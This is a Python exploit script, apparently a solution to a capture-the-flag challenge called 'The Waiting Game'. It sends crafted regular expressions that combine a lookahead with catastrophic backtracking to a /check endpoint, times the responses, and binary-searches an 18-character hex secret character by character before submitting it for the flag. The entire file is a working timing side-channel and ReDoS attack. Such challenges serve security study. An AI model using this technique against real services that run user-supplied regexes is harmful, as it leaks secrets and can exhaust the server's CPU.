#!/usr/bin/env python3
import argparse
import requests
import shutil
import subprocess
import sys
import time

ALPHABET = "0123456789abcdef"
SECRET_LEN = 18
THRESHOLD_MS = 1.0


def check(session, base_url, position, chars):
    pattern = (
        rf"^(?=.{position}[{chars}])"
        rf"(?:[0-9a-f]+)+$"
    )
    response = session.post(
        base_url.rstrip("/") + "/check",
        json={"pattern": pattern},
        timeout=10,
    )
    response.raise_for_status()
    data = response.json()
    return float(data["elapsed_ms"]), data


def calibrate(session, base_url, timeout):
    samples = [check(session, base_url, 0, ALPHABET)[0] for _ in range(3)]
    threshold = max(samples) + 1.0
    return threshold


def predicate(session, base_url, position, chars, threshold, gap, timeout):
    elapsed, data = check(session, base_url, position, chars)
    return elapsed > threshold, elapsed, data


def submit_guess(session, base_url, guess, timeout):
    response = session.post(
        base_url.rstrip("/") + "/submit",
        json={"guess": guess},
        timeout=timeout,
    )
    response.raise_for_status()
    return response.json()


def copy_flag(flag):
    xclip = shutil.which("xclip")
    if not xclip:
        return False
    try:
        subprocess.run(
            [xclip, "-selection", "clipboard"],
            input=flag,
            text=True,
            check=True,
            timeout=3,
        )
        return True
    except (subprocess.SubprocessError, OSError):
        return False


def recover(base_url, timeout):
    session = requests.Session()

    try:
        response = session.get(base_url.rstrip("/") + "/", timeout=timeout)
        response.raise_for_status()
        print("[+] Service reachable")
    except requests.RequestException as exc:
        raise RuntimeError(
            f"Cannot reach {base_url}: {exc}\n"
            "The supplied source implements HTTP. Check that the instance is "
            "running and that its address is http://HOST:PORT, not an nc command."
        ) from exc

    threshold = calibrate(session, base_url, timeout)
    recovered = ""

    for position in range(SECRET_LEN):
        candidates = list(ALPHABET)

        while len(candidates) > 1:
            middle = len(candidates) // 2
            left = candidates[:middle]
            right = candidates[middle:]

            slow, elapsed, data = predicate(
                session,
                base_url,
                position,
                "".join(left),
                threshold,
                0,
                timeout,
            )
            candidates = left if slow else right
            remaining = data.get("requests_remaining", "?")
            print(
                f"[.] pos={position + 1:02d} time={elapsed:.2f} ms "
                f"candidate={''.join(candidates)} remaining={remaining}",
                flush=True,
            )

        recovered += candidates[0]
        print(f"[+] Recovered prefix: {recovered}", flush=True)

    result = submit_guess(session, base_url, recovered, timeout)
    print(f"[+] Submit response: {result}")

    if result.get("correct") and isinstance(result.get("flag"), str):
        flag = result["flag"]
        print(f"[+] FLAG: {flag}")
        if copy_flag(flag):
            print("[+] Flag copied to clipboard")
    else:
        print("[-] Guess was rejected")


def main():
    parser = argparse.ArgumentParser(
        description="Exploit the CPU-time side channel in The Waiting Game"
    )
    parser.add_argument("url", help="HTTP base URL, e.g. http://HOST:PORT")
    parser.add_argument("--timeout", type=float, default=8.0)
    args = parser.parse_args()

    try:
        recover(args.url, args.timeout)
    except Exception as exc:
        print(f"[-] {exc}", file=sys.stderr)
        sys.exit(1)


if __name__ == "__main__":
    main()
